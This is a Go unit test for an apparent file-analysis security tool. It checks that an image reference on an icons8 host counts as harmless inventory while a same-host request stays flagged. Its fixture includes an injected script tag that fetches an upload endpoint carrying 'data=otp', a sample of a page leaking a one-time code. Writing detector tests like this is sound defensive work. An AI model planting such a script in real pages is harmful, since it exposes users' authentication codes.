package pipeline

import (
	"strings"
	"testing"

	"mega-analyzer/pkg/internal/types"
)

func TestIconServiceQueryIsInventoryWithoutHidingSameHostEndpoint(t *testing.T) {
	for _, reverse := range []bool{false, true} {
		image := `<img src="https://img.icons8.com/?size=96&id=zB8j6RfneRmV&format=png">`
		request := `<script>fetch("https://img.icons8.com/api/upload?data=otp");</script>`
		content := image + "\n" + request
		if reverse {
			content = request + "\n" + image
		}
		ctx := makeCtx(content)
		ctx.FileType = types.FileTypeText
		file := &types.FileAnalysis{Path: "assets/method.html"}
		NewEndpointDetector().Detect(ctx, file)
		var images, endpoints int
		for _, m := range file.Matches {
			if m.Metadata["rule_id"] == "network.static_asset_reference" {
				images++
				if m.Severity != types.SeverityInfo || m.Score != 0 || m.IsCritical || m.Metadata["finding_kind"] != "inventory" || m.Category != types.CategoryNetwork {
					t.Fatalf("image adds risk: %+v", m)
				}
			} else if strings.Contains(m.Pattern, "/api/upload") {
				endpoints++
				if m.Metadata["finding_kind"] == "inventory" {
					t.Fatalf("actual request was hidden: %+v", m)
				}
			}
		}
		if images != 1 || endpoints != 1 || len(file.NetworkReferences) != 1 {
			t.Fatalf("reverse=%v image=%d endpoint=%d refs=%+v matches=%+v", reverse, images, endpoints, file.NetworkReferences, file.Matches)
		}
	}
}
